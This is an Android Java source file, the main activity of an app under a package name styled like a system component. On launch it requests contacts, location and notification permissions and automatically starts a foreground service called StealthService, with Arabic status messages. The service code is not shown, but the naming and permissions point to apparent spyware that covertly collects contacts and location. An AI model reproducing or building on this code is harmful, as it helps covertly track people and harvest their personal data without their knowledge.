package com.android.djpewpac;

import android.app.Activity;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.util.Log;
import android.widget.Button;
import android.widget.TextView;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {
    private static final String TAG = "MainActivity";
    private static final int REQ_PERMISSIONS = 1001;

    private TextView tvStatus;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        tvStatus = findViewById(R.id.tvStatus);
        Button btnPermissions = findViewById(R.id.btnPermissions);
        Button btnStart = findViewById(R.id.btnStartService);
        Button btnStop = findViewById(R.id.btnStopService);

        btnPermissions.setOnClickListener(v -> requestNeededPermissions());
        btnStart.setOnClickListener(v -> startStealthService());
        btnStop.setOnClickListener(v -> stopStealthService());

        refreshPermissionStatus();
        requestNeededPermissions();
    }

    private void requestNeededPermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            List<String> needed = new ArrayList<>();

            if (checkSelfPermission(android.Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
                needed.add(android.Manifest.permission.READ_CONTACTS);
            }
            if (checkSelfPermission(android.Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
                needed.add(android.Manifest.permission.ACCESS_FINE_LOCATION);
            }
            if (checkSelfPermission(android.Manifest.permission.ACCESS_COARSE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
                needed.add(android.Manifest.permission.ACCESS_COARSE_LOCATION);
            }
            if (Build.VERSION.SDK_INT >= 33 &&
                checkSelfPermission("android.permission.POST_NOTIFICATIONS") != PackageManager.PERMISSION_GRANTED) {
                needed.add("android.permission.POST_NOTIFICATIONS");
            }

            if (!needed.isEmpty()) {
                requestPermissions(needed.toArray(new String[0]), REQ_PERMISSIONS);
                return;
            }
        }

        refreshPermissionStatus();
        startStealthService();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQ_PERMISSIONS) {
            refreshPermissionStatus();
            startStealthService();
        }
    }

    private void refreshPermissionStatus() {
        if (tvStatus == null) return;
        boolean contacts = Build.VERSION.SDK_INT < Build.VERSION_CODES.M ||
            checkSelfPermission(android.Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED;
        boolean loc = Build.VERSION.SDK_INT < Build.VERSION_CODES.M ||
            checkSelfPermission(android.Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED ||
            checkSelfPermission(android.Manifest.permission.ACCESS_COARSE_LOCATION) == PackageManager.PERMISSION_GRANTED;
        boolean notif = Build.VERSION.SDK_INT < 33 ||
            checkSelfPermission("android.permission.POST_NOTIFICATIONS") == PackageManager.PERMISSION_GRANTED;

        tvStatus.setText("الأذونات: جهات الاتصال=" + contacts + " | الموقع=" + loc + " | الإشعارات=" + notif);
    }

    private void startStealthService() {
        try {
            Intent svc = new Intent(this, StealthService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(svc);
            } else {
                startService(svc);
            }
            if (tvStatus != null) {
                tvStatus.append("\nحالة الخدمة: قيد التشغيل");
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to start service", e);
            if (tvStatus != null) {
                tvStatus.append("\nخطأ تشغيل الخدمة: " + e.getMessage());
            }
        }
    }

    private void stopStealthService() {
        try {
            stopService(new Intent(this, StealthService.class));
            if (tvStatus != null) {
                tvStatus.append("\nحالة الخدمة: متوقفة");
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to stop service", e);
        }
    }
    }
